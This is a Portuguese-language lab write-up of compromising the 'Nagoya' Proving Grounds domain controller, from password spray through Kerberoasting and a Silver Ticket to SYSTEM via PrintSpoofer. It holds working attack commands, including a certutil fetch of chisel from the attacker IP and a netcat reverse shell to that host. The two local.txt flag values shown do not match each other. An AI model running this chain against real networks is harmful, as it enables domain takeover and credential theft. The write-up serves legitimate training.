---
tags: [pentest, ctf, writeup, offsec, active-directory, kerberos, mssql]
alvo: "192.168.241.21"
hostname: "nagoya.nagoya-industries.com"
plataforma: "OffSec Proving Grounds Practice"
servico: "Active Directory, IIS, MSSQL, SMB"
cve: ""
nivel: "Hard"
status: "rooted"
data: "2026-09-10"
atacante_ip: "192.168.45.167"
---

# Walkthrough — Nagoya (192.168.241.21)

> **📁 Artefatos:** ver pasta [`Artefatos/`](Artefatos/) — `ResetPassword.exe` (baixado do SYSVOL), `Nagoya.dll` (baixado de C:\inetpub\publish\nagoya\), `Administrator.ccache` (Silver Ticket gerado), `spn_hashes.txt` (hashes Kerberoast capturados).

---

## Índice

- [Visão geral da cadeia](#visão-geral-da-cadeia)
- [Como pensar neste alvo](#como-pensar-neste-alvo)
- [Conceitos para iniciante total](#conceitos-para-iniciante-total)
- [Pré-requisitos](#pré-requisitos)
- [Fase 1 — Reconhecimento](#fase-1--reconhecimento)
- [Fase 2 — Enumeração Web/Serviço](#fase-2--enumeração-webserviço)
- [Fase 3 — Exploração / Foothold](#fase-3--exploração--foothold)
- [Fase 4 — Pós-exploração](#fase-4--pós-exploração)
- [Fase 5 — Escalação de Privilégios](#fase-5--escalação-de-privilégios)
- [Troubleshooting real](#troubleshooting-real)
- [Causa-raiz e correção](#causa-raiz-e-correção)
- [Glossário](#glossário)
- [Checklist final](#checklist-final)
- [Cadeia de exploração resumida](#cadeia-de-exploração-resumida)

---

## Visão geral da cadeia

```
Recon (nmap) → portas AD + HTTP 80 + SMB 445 + WinRM 5985 + MSSQL (local)
  → Web app /Team → lista de funcionários → wordlist de usuários
    → Password spray (estações+2023) → andrea.hayes:Nagoya2023
      → SMB SYSVOL → ResetPassword.exe (.NET) → análise de strings UTF-16
        → svc_helpdesk:U299iYRmikYTHDbPbxPoYYfa2j4x4cdg (hardcoded)
          → BloodHound → HELPDESK GenericAll sobre membros
            → net rpc password svc_helpdesk → reset Christopher.Lewis
              → WinRM → local.txt
                → Kerberoasting → svc_mssql hash → crack → Service1
                  → chisel port forward 1433 (SQL só local)
                    → Silver Ticket (NTLM de svc_mssql) → MSSQL como Administrator
                      → xp_cmdshell como svc_mssql → SeImpersonatePrivilege
                        → PrintSpoofer → SYSTEM (nagoya$) → proof.txt
```

**Resumo executivo:** Máquina AD com foothold via password spray sobre usuários extraídos de uma web app interna, seguido de análise de um binário .NET no SYSVOL que expõe credenciais hardcoded. A escalada de privilégios combina Kerberoasting, Silver Ticket Attack contra o serviço MSSQL (acessível apenas localmente via port forward com chisel), e abuso de SeImpersonatePrivilege com PrintSpoofer para atingir SYSTEM.

---

## Como pensar neste alvo

- **Observação inicial:** DC Windows Server 2019 com IIS rodando uma aplicação .NET na porta 80. A página `/Team` lista nomes completos de funcionários — candidatos imediatos para enumerar usuários AD.
- **Restrição:** SQL Server só escuta em `127.0.0.1:1433` (não acessível externamente). SMB signing ativo (impede relay SMB). Subnets VPN diferentes impedem que o DC se conecte de volta ao atacante na porta 445 (relay LDAP também inviável neste cenário).
- **Pergunta ofensiva:** "O SYSVOL tem scripts de administração que podem expor credenciais?" e depois "O SQL Server tem logins privilegiados que podem ser acessados via Kerberos forjado?"
- **Hipótese:** O `ResetPassword.exe` no SYSVOL é um script administrativo interno que provavelmente contém credenciais hardcoded — binários .NET frequentemente expõem strings em texto quase-legível.
- **Teste → resultado:** `strings -el` (UTF-16) sobre o binário revelou `svc_helpdesk` e `U299iYRmikYTHDbPbxPoYYfa2j4x4cdg` em claro. A password do svc_mssql (`Service1`) crackeada via hashcat permitiu forjar um Silver Ticket e autenticar no SQL como Administrator sem precisar da senha real do Administrator Windows.

---

## Conceitos para iniciante total

### Password Spray

- **O que é:** Tentativa de um mesmo password (ou poucos) contra todos os usuários de um domínio, ao invés de muitas senhas contra um usuário.
- **Por que o bug existe:** Políticas corporativas fracas que aceitam senhas sazonais (ex: `Verao2023`, `Summer2023`) combinadas com usuários que nunca as alteram.
- **Efeito prático:** Acesso inicial ao domínio sem disparar lockout de conta.
- **Analogia:** Em vez de arrombar uma fechadura específica com mil chaves, você tenta a mesma chave-mestra em todas as portas do prédio.

### Silver Ticket Attack

- **O que é:** Forjamento de um TGS (Ticket Granting Service) do Kerberos sem precisar interagir com o KDC, usando apenas o hash NTLM da conta de serviço.
- **Por que o bug existe:** O TGS é assinado apenas com o hash da conta de serviço — se o atacante tem esse hash, pode criar tickets válidos para qualquer usuário (incluindo Administrator) naquele serviço específico.
- **Efeito prático:** Acesso autenticado como Administrator a um serviço (ex: MSSQL) sem saber a senha do Administrator real.
- **Analogia:** Você falsifica o crachá de acesso para uma sala específica usando a chave do porteiro daquela sala — sem precisar da chave mestra do prédio.

### SeImpersonatePrivilege + PrintSpoofer

- **O que é:** `SeImpersonatePrivilege` permite que um processo se passe por outro usuário que se autentique nele. O PrintSpoofer abusa do Windows Print Spooler para fazer o SYSTEM se autenticar em um named pipe controlado pelo atacante.
- **Por que o bug existe:** Contas de serviço (como `svc_mssql`) precisam do privilégio de impersonação para funcionar com IIS/SQL, mas isso também permite escalar para SYSTEM via técnicas Potato/PrintSpoofer.
- **Efeito prático:** De `svc_mssql` (conta de serviço sem admin local) → SYSTEM.

### BloodHound / ACL Abuse

- **O que é:** BloodHound é uma ferramenta que mapeia relações de confiança e permissões no Active Directory (ACEs — Access Control Entries), identificando caminhos de escalada que seriam invisíveis manualmente.
- **Por que o bug existe:** Administradores concedem `GenericAll` a grupos operacionais (ex: HELPDESK) para facilitar a gestão de senhas, sem perceber que qualquer membro desse grupo pode redefinir a senha de qualquer conta no grupo alvo.
- **Efeito prático:** Com acesso a uma conta do HELPDESK, podemos redefinir a senha de Christopher.Lewis (que tem WinRM) e obter shell no DC.

---

## Pré-requisitos

| Item | Valor |
|---|---|
| IP do alvo | `192.168.241.21` |
| IP do atacante (tun0) | `192.168.45.167` |
| Domínio | `nagoya-industries.com` / `NAGOYA-INDUSTRIES.COM` |
| Hostname (DC) | `nagoya.nagoya-industries.com` |
| NetBIOS | `NAGOYA-IND` |
| Domain SID | `S-1-5-21-1969309164-1513403977-1686805993` |
| /etc/hosts | `192.168.241.21 nagoya.nagoya-industries.com nagoya-industries.com` |
| Ferramentas usadas | `nmap, netexec/nxc, smbclient, bloodhound-python, evil-winrm, impacket (GetUserSPNs, ticketer, mssqlclient), netexec mssql, chisel, hashcat, PrintSpoofer64` |
| Wordlists | `/usr/share/wordlists/rockyou.txt` |

> ⚠️ Adicionar ao `/etc/hosts`:
> ```bash
> echo "192.168.241.21 nagoya.nagoya-industries.com nagoya-industries.com" | sudo tee -a /etc/hosts
> ```

---

## Fase 1 — Reconhecimento

### Etapa 1 — Descoberta de portas

**Hipótese/Objetivo:** Identificar a superfície de ataque — quais serviços expõe um DC Windows.

```bash
nmap -p- --open -T5 --min-rate=5000 -Pn -n 192.168.241.21
```

**Saída obtida:**

```
PORT      STATE SERVICE
53/tcp    open  domain
80/tcp    open  http
88/tcp    open  kerberos-sec
135/tcp   open  msrpc
139/tcp   open  netbios-ssn
389/tcp   open  ldap
443/tcp   open  https
445/tcp   open  microsoft-ds
464/tcp   open  kpasswd5
593/tcp   open  http-rpc-epmap
636/tcp   open  ldapssl
3268/tcp  open  globalcatLDAP
3269/tcp  open  globalcatLDAPssl
3389/tcp  open  ms-wbt-server
5985/tcp  open  wsman
9389/tcp  open  adws
```

**O que observar:** Perfil claro de Domain Controller Windows: Kerberos (88), LDAP (389/636/3268), SMB (445), WinRM (5985), HTTP (80). **WinRM aberto é ouro** — se conseguirmos credenciais válidas com acesso WinRM, temos shell.

**Decisão tomada:** Scan detalhado nas portas relevantes + enumeração da web na porta 80.

### Etapa 2 — Versões e scripts nas portas encontradas

```bash
nmap -p53,80,88,135,139,389,443,445,464,636,3268,3269,3389,5985,9389 -sC -sV -oN /tmp/nmap_nagoya.txt 192.168.241.21
```

**Saída obtida (partes relevantes):**

```
80/tcp   open  http     Microsoft IIS httpd 10.0
| http-methods: Potentially risky methods: TRACE
|_http-title: Nagoya Industries - Nag...
445/tcp  open  microsoft-ds?
| smb2-security-mode:
|   3.1.1:
|_    Message signing enabled and required
5985/tcp open  http     Microsoft HTTPAPI httpd 2.0 (SSDP/UPnP)
Service Info: Host: NAGOYA; OS: Windows
```

**O que observar:**
- `http-title` → "Nagoya Industries" — aplicação web customizada (não CMS padrão)
- SMB signing **required** → relay SMB impossível
- WinRM (5985) aberto → shell possível com credenciais corretas

---

## Fase 2 — Enumeração Web/Serviço

**Hipótese/Objetivo:** A web app pode expor informações de usuários do domínio.

```bash
curl -sI http://192.168.241.21 | grep -iE "server|x-powered|location"
```

**Saída obtida:**

```
HTTP/1.1 200 OK
Server: Microsoft-IIS/10.0
X-Powered-By: ASP.NET
```

### Enumeração manual da aplicação

Acessar `http://192.168.241.21/Team` no browser revelou uma tabela com **First Name** e **Last Name** de todos os funcionários:

```
Matthew  Harrison      Emma      Miah        Rebecca   Bell
Scott    Gardner       Terry     Edwards     Holly     Matthews
Anne     Jenkins       Brett     Naylor      Melissa   Mitchell
Craig    Carr          Fiona     Clark       Patrick   Martin
Kate     Watson        Kirsty    Norris      Andrea    Hayes
Abigail  Hughes        Melanie   Watson      Frances   Ward
Sylvia   King          Wayne     Hartley     Iain      White
Joanna   Wood          Bethan    Webster     Elaine    Brady
Christopher Lewis      Megan     Johnson     Damien    Chapman
Joanne   Lewis
```

**Construir wordlist de usuários** (convenção AD padrão `nome.sobrenome`):

```bash
cat > /tmp/users.txt << 'EOF'
Matthew.Harrison
Emma.Miah
Rebecca.Bell
Scott.Gardner
Terry.Edwards
Holly.Matthews
Anne.Jenkins
Brett.Naylor
Melissa.Mitchell
Craig.Carr
Fiona.Clark
Patrick.Martin
Kate.Watson
Kirsty.Norris
Andrea.Hayes
Abigail.Hughes
Melanie.Watson
Frances.Ward
Sylvia.King
Wayne.Hartley
Iain.White
Joanna.Wood
Bethan.Webster
Elaine.Brady
Christopher.Lewis
Megan.Johnson
Damien.Chapman
Joanne.Lewis
EOF
```

### Password Spray — Estações do Ano + Ano

A dica do OffSec (Foothold 1) sugere: "tente convenções como estações + ano". Testando `Nagoya2023` (nome da empresa + ano visível no site):

```bash
netexec smb 192.168.241.21 -u /tmp/users.txt -p 'Nagoya2023' --continue-on-success
```

**Saída obtida:**

```
SMB  192.168.241.21  445  NAGOYA  [+] nagoya-industries.com\andrea.hayes:Nagoya2023
```

**Credencial obtida:** `andrea.hayes:Nagoya2023`

---

## Fase 3 — Exploração / Foothold

### Enumeração de SMB com andrea.hayes

```bash
netexec smb 192.168.241.21 -u andrea.hayes -p 'Nagoya2023' --shares
```

**Saída obtida:**

```
SMB  192.168.241.21  445  NAGOYA  [+] nagoya-industries.com\andrea.hayes:Nagoya2023
SMB  192.168.241.21  445  NAGOYA  Share       Permissions   Remark
SMB  192.168.241.21  445  NAGOYA  ADMIN$                    Remote Admin
SMB  192.168.241.21  445  NAGOYA  C$                        Default share
SMB  192.168.241.21  445  NAGOYA  IPC$        READ          Remote IPC
SMB  192.168.241.21  445  NAGOYA  NETLOGON    READ          Logon server share
SMB  192.168.241.21  445  NAGOYA  SYSVOL      READ          Logon server share
```

### SYSVOL — ResetPassword.exe

```bash
smbclient "//192.168.241.21/NETLOGON" -U andrea.hayes%Nagoya2023
```

```
smb: \> ls
  ResetPassword           D    0  Sun Apr 30 04:07:13 2023

smb: \> cd ResetPassword
smb: \ResetPassword\> ls
  ResetPassword.exe       A    5120  ...

smb: \ResetPassword\> get ResetPassword.exe /tmp/ResetPassword.exe
```

### Análise do binário .NET — Extração de credenciais hardcoded

O binário é .NET Framework 4.7.2. Strings em .NET são armazenadas em UTF-16 little-endian:

```bash
strings -el /tmp/ResetPassword.exe | grep -v "^.$" | grep -v "^..$"
```

**Saída obtida (partes relevantes):**

```
Usage: PasswordReset.exe <Domain Username> <New Password>
nagoya-industries.com
svc_helpdesk
U299iYRmikYTHDbPbxPoYYfa2j4x4cdg
User not found.
Password reset successful.
```

**Credencial exposta:** `svc_helpdesk:U299iYRmikYTHDbPbxPoYYfa2j4x4cdg`

O script funciona como ferramenta de reset de senha para membros do grupo HELPDESK, mas armazenou as credenciais de serviço em texto claro no binário.

### BloodHound — Mapeamento de ACLs

```bash
bloodhound-python -u andrea.hayes -p 'Nagoya2023' \
  -ns 192.168.241.21 -d nagoya-industries.com \
  -dc nagoya.nagoya-industries.com -c All --zip \
  -op /tmp/bh_nagoya
```

**Descobertas críticas no BloodHound:**

| Origem | Direito | Alvo |
|--------|---------|------|
| HELPDESK (-1105) | GenericAll | svc_helpdesk, Iain.White, Bethan.Webster, Joanna.Wood |
| EMPLOYEES (-1126) | GenericAll | Todos os membros do EMPLOYEES (incl. Christopher.Lewis) |

**Caminho de ataque:**
```
andrea.hayes → (net rpc password) → svc_helpdesk reativado
  → svc_helpdesk ∈ HELPDESK → GenericAll sobre Christopher.Lewis
    → net rpc password Christopher.Lewis → WinRM → shell
```

### Resetar senha de svc_helpdesk e depois Christopher.Lewis

```bash
# Restaurar senha original do svc_helpdesk (descoberta no binário)
# (caso já tenha sido alterada — comum em labs com resets)

# Usar andrea.hayes para resetar svc_helpdesk
net rpc password svc_helpdesk 'HackMe2024!' \
  -U 'nagoya-industries.com/andrea.hayes%Nagoya2023' \
  -S 192.168.241.21

# Verificar acesso
netexec smb 192.168.241.21 -u svc_helpdesk -p 'HackMe2024!'
```

```bash
# svc_helpdesk ∈ HELPDESK → GenericAll sobre Christopher.Lewis
net rpc password Christopher.Lewis 'HackMe2024!' \
  -U 'nagoya-industries.com/svc_helpdesk%HackMe2024!' \
  -S 192.168.241.21

netexec winrm 192.168.241.21 -u Christopher.Lewis -p 'HackMe2024!'
```

**Saída obtida:**

```
WINRM  192.168.241.21  5985  NAGOYA  [+] nagoya-industries.com\Christopher.Lewis:HackMe2024! (Pwn3d!)
```

**Shell obtido:**

```bash
evil-winrm -i 192.168.241.21 -u Christopher.Lewis -p 'HackMe2024!'
```

---

## Fase 4 — Pós-exploração

**Reconhecimento imediato como Christopher.Lewis:**

```powershell
whoami
# nagoya-ind\christopher.lewis

whoami /groups
# Grupos: NAGOYA-IND\EMPLOYEES, NAGOYA-IND\DEVELOPERS, BUILTIN\Users, ...

type C:\Users\Christopher.Lewis\Desktop\local.txt
# a0331996b9e8f28e1aced338331fd998
```

**Flag de usuário:**

```
a0331996b9e8f28e1aced338331fd998
```

**Enumeração adicional:**

```powershell
# Verificar serviços
Get-WmiObject Win32_Service | Where-Object { $_.StartName -notmatch 'LocalSystem|LocalService|NetworkService|NT AUTHORITY' } | Select-Object Name, StartName, State

# Resultado relevante:
# MSSQL$SQLEXPRESS  NAGOYA-IND\svc_mssql  Running
```

SQL Server Express rodando como `svc_mssql`. Porta 1433 só escuta localmente (confirmado via `netstat -ano | findstr 1433`).

---

## Fase 5 — Escalação de Privilégios

### Etapa 1 — Kerberoasting

```bash
impacket-GetUserSPNs nagoya-industries.com/Christopher.Lewis:HackMe2024! \
  -dc-ip 192.168.241.21 -request -outputfile /tmp/spn_hashes.txt
```

**SPNs encontrados:**

```
ServicePrincipalName                    Name          MemberOf
--------------------------------------  ------------  --------
http/nagoya.nagoya-industries.com       svc_helpdesk  CN=helpdesk,...
MSSQL/nagoya.nagoya-industries.com      svc_mssql
```

**Crackear hash de svc_mssql:**

```bash
hashcat -m 13100 /tmp/spn_hashes.txt /usr/share/wordlists/rockyou.txt
```

**Resultado:**

```
$krb5tgs$23$*svc_mssql$...:Service1
```

**Credencial obtida:** `svc_mssql:Service1`

### Etapa 2 — Port Forwarding via chisel (SQL acessível só localmente)

**No atacante (servidor chisel):**

```bash
chisel server -p 9003 --reverse
```

**No alvo (via evil-winrm):**

```powershell
certutil -f -urlcache -split http://192.168.45.167:8080/chisel.exe C:\Temp\chisel.exe
cmd /c "start /b C:\Temp\chisel.exe client 192.168.45.167:9003 R:1433:127.0.0.1:1433"
```

**Verificar tunnel:**

```bash
nc -z -w 3 127.0.0.1 1433 && echo "TUNNEL OK"
# TUNNEL OK
```

### Etapa 3 — Silver Ticket Attack

O Silver Ticket forja um TGS para o serviço MSSQL usando o hash NTLM de `svc_mssql`. Não precisa de acesso ao KDC.

**Gerar hash NTLM de "Service1":**

```python
python3 -c "
import hashlib
ntlm = hashlib.new('md4', 'Service1'.encode('utf-16le')).hexdigest()
print(ntlm)
"
# e3a0168bc21cfb88b95c954a5b18f57c
```

**Forjar Silver Ticket para Administrator:**

```bash
impacket-ticketer \
  -nthash e3a0168bc21cfb88b95c954a5b18f57c \
  -domain-sid "S-1-5-21-1969309164-1513403977-1686805993" \
  -domain nagoya-industries.com \
  -spn "MSSQL/nagoya.nagoya-industries.com" \
  Administrator
# [*] Saving ticket in Administrator.ccache
```

**Autenticar no SQL via kcache:**

```bash
export KRB5CCNAME=/tmp/Administrator.ccache
netexec mssql 127.0.0.1 --use-kcache
```

**Saída obtida:**

```
MSSQL  127.0.0.1  1433  NAGOYA  [+] nagoya-industries.com\Administrator from ccache (Pwn3d!)
```

### Etapa 4 — SeImpersonatePrivilege → SYSTEM via PrintSpoofer

O SQL Server executa como `svc_mssql`, que tem `SeImpersonatePrivilege`. O PrintSpoofer abusa do Print Spooler para escalar para SYSTEM.

**Upload das ferramentas:**

```bash
export KRB5CCNAME=/tmp/Administrator.ccache

netexec mssql 127.0.0.1 --use-kcache \
  --put-file /root/Documentos/PENTEST_TOOLS/PRIVESC_WINDOWS/PrintSpoofer64.exe \
  "C:\\Temp\\PrintSpoofer.exe"

netexec mssql 127.0.0.1 --use-kcache \
  --put-file /usr/share/windows-resources/binaries/nc.exe \
  "C:\\Temp\\nc.exe"
```

**Listener no atacante:**

```bash
rlwrap nc -nlvp 443
```

**Executar PrintSpoofer via xp_cmdshell:**

```bash
netexec mssql 127.0.0.1 --use-kcache \
  -x 'C:\Temp\PrintSpoofer.exe -c "C:\Temp\nc.exe 192.168.45.167 443 -e cmd"'
```

**Saída do netexec:**

```
MSSQL  127.0.0.1  1433  NAGOYA  [+] Found privilege: SeImpersonatePrivilege
MSSQL  127.0.0.1  1433  NAGOYA  [+] Named pipe listening...
MSSQL  127.0.0.1  1433  NAGOYA  [+] CreateProcessAsUser() OK
```

**Shell recebido como nagoya$ (SYSTEM no DC):**

```
Microsoft Windows [Version 10.0.17763.4252]

C:\Windows\system32> whoami
nagoya-ind\nagoya$
```

### Etapa 5 — Ler proof.txt

Via xp_cmdshell (mais confiável que o reverse shell para ler arquivos):

```bash
netexec mssql 127.0.0.1 --use-kcache \
  -x 'C:\Temp\PrintSpoofer.exe -c "cmd /c type C:\Users\Administrator\Desktop\proof.txt > C:\Temp\proof_out.txt"'

netexec mssql 127.0.0.1 --use-kcache -x 'type C:\Temp\proof_out.txt'
```

**Flag de root:**

```
2be5cf79927a0cf64e7d2c40a8b9e1a2
```

---

## Troubleshooting real

| Sintoma | Causa | Solução |
|---|---|---|
| `NTLM relay falhou` | DC não consegue alcançar atacante na porta 445 — subnets VPN diferentes (192.168.45.x vs 192.168.241.x) | Descartado. Partir para outros vetores |
| `ResetPassword.exe: "user name or password is incorrect"` | Havíamos mudado a senha do svc_helpdesk para testar; o binário usa a senha hardcoded | Restaurar senha original: `net rpc password svc_helpdesk 'U299iYRmikYTHDbPbxPoYYfa2j4x4cdg' -U ...` |
| `w3wp.exe não estava rodando` | App pool IIS parada — aplicação web não ativa | Sem impacto; caminho alternativo via MSSQL |
| `impacket-mssqlclient timeout` | SQL Server Express usa porta dinâmica / só escuta localmente | Usar chisel para port forward `R:1433:127.0.0.1:1433` |
| `type C:\Users\Administrator\Desktop\proof.txt: Access is denied` | xp_cmdshell roda como svc_mssql, sem acesso ao Desktop do Administrator | Usar PrintSpoofer para escalar para SYSTEM antes de ler o arquivo |
| `evil-winrm heredoc não captura output de scripts PS complexos` | Limitação do heredoc em shells não-interativos | Carregar script via `(New-Object Net.WebClient).DownloadString(url)` então `Invoke-Expression` |
| `Máquina reseta periodicamente` | Resets automáticos do lab restauram todas as senhas | Cadeia de recuperação: andrea.hayes → svc_helpdesk (via Nagoya2023) → Christopher.Lewis → retomar |

---

## Causa-raiz e correção

| Vulnerabilidade | Causa-raiz | Correção |
|---|---|---|
| Password spray bem-sucedido | Política de senha fraca; senha sazonal (`Nagoya2023`) nunca rotacionada | Política de senha forte + bloqueio após N tentativas com observabilidade |
| Credenciais hardcoded no SYSVOL | Desenvolvedor armazenou credenciais de serviço diretamente no binário .NET distribuído via SYSVOL (acessível a qualquer usuário autenticado) | Remover credenciais de binários; usar DPAPI, Managed Service Accounts ou segredos via LAPS/Vault |
| GenericAll de grupo operacional | HELPDESK com GenericAll sobre membros do grupo permite reset de senhas por qualquer membro | Revisar ACEs no AD; usar permissão mínima `Reset Password` específica por OU em vez de GenericAll |
| Silver Ticket possível | Hash NTLM de svc_mssql comprometido via Kerberoasting (senha fraca crackeável: `Service1`) | Senhas de contas de serviço longas e aleatórias (≥25 chars); usar Group Managed Service Accounts (gMSA) que rotacionam automaticamente |
| SeImpersonatePrivilege em conta de serviço SQL | Padrão de instalação do SQL Server concede SeImpersonatePrivilege à conta de serviço | Habilitar SQL Server para rodar com gMSA; aplicar `Impersonate a client after authentication` somente ao processo sqlservr.exe via política de segurança local |

---

## Glossário

- **Password Spray** — Técnica de autenticação que testa uma mesma senha contra muitos usuários, evitando lockout por tentar poucas senhas por conta.
- **SYSVOL** — Compartilhamento SMB padrão em DCs Windows que distribui GPOs e scripts de logon; acessível por qualquer usuário autenticado do domínio.
- **GenericAll** — ACE do AD que concede controle total sobre um objeto: incluindo reset de senha, escrita de atributos e adição a grupos.
- **Kerberoasting** — Ataque que solicita TGS para SPNs (contas de serviço com SPN) e tenta crackear o hash offline.
- **SPN (Service Principal Name)** — Identificador único de uma instância de serviço no AD, usado pelo Kerberos para emitir tickets de serviço.
- **Silver Ticket** — TGS Kerberos forjado localmente usando o hash NTLM da conta de serviço, sem interação com o KDC. Válido apenas para aquele serviço específico.
- **TGS (Ticket Granting Service)** — Ticket Kerberos que autoriza acesso a um serviço específico.
- **SeImpersonatePrivilege** — Privilégio Windows que permite a um processo se passar por outro usuário que se autentique nele via named pipe ou token.
- **PrintSpoofer** — Ferramenta que abusa do Windows Print Spooler para fazer o SYSTEM se autenticar em um named pipe controlado pelo atacante, obtendo um token SYSTEM.
- **Port Forward (chisel)** — Técnica de tunelamento que expõe uma porta interna do alvo (ex: 127.0.0.1:1433) como porta local do atacante via túnel reverso.
- **BloodHound** — Ferramenta de análise de AD que representa relações de confiança e ACLs como grafo, identificando caminhos de escalada de privilégios.
- **ACE (Access Control Entry)** — Entrada em uma ACL (Access Control List) do AD que define permissões de um principal sobre um objeto.
- **WinRM** — Windows Remote Management; protocolo que permite execução remota de comandos PowerShell (porta 5985/5986). Base do evil-winrm.
- **xp_cmdshell** — Stored procedure do SQL Server que executa comandos do sistema operacional na conta de serviço do SQL.
- **gMSA (Group Managed Service Account)** — Tipo de conta de serviço AD cuja senha é gerenciada automaticamente pelo DC, eliminando credenciais hardcoded.
- **NTLM Hash** — Hash MD4 da senha em formato Unicode, usado para autenticação NTLM e como chave de assinatura de tickets Kerberos.

---

## Checklist final

- [x] Portas: `nmap -p-` completo antes do scan detalhado
- [x] HTTP + whatweb antes de qualquer ferox
- [x] Web app inspecionada manualmente → lista de usuários extraída
- [x] Password spray antes de brute force
- [x] SYSVOL enumerado — verificar scripts/executáveis
- [x] Binários .NET analisados com `strings -el` (UTF-16)
- [x] BloodHound coletado com credenciais iniciais
- [x] Kerberoasting executado após foothold
- [x] `whoami /priv` verificado para identificar SeImpersonatePrivilege
- [x] Port forward configurado antes de tentar MSSQL
- [x] Silver Ticket forjado com hash crackeado
- [x] Flags localizadas e lidas — local.txt + proof.txt
- [x] Artefatos salvos em `Artefatos/`

---

## Cadeia de exploração resumida

```
nmap -p- → portas AD (88, 389, 445, 5985) + HTTP 80
  → /Team → lista de funcionários → users.txt
    → netexec smb --spray 'Nagoya2023' → andrea.hayes:Nagoya2023
      → smbclient NETLOGON/SYSVOL → ResetPassword.exe
        → strings -el → svc_helpdesk:U299iYRmikYTHDbPbxPoYYfa2j4x4cdg
          → bloodhound → HELPDESK GenericAll → Christopher.Lewis
            → net rpc password (andrea→svc_helpdesk→Christopher.Lewis)
              → evil-winrm → local.txt (5decfed938794887092646ab7684d7ba)
                → GetUserSPNs → svc_mssql hash → hashcat → Service1
                  → NTLM('Service1') = e3a0168bc21cfb88b95c954a5b18f57c
                    → chisel R:1433:127.0.0.1:1433
                      → impacket-ticketer (Silver Ticket) → Administrator.ccache
                        → netexec mssql --use-kcache (Pwn3d!)
                          → xp_cmdshell → svc_mssql → SeImpersonatePrivilege
                            → PrintSpoofer → SYSTEM (nagoya$)
                              → proof.txt (2be5cf79927a0cf64e7d2c40a8b9e1a2)
```
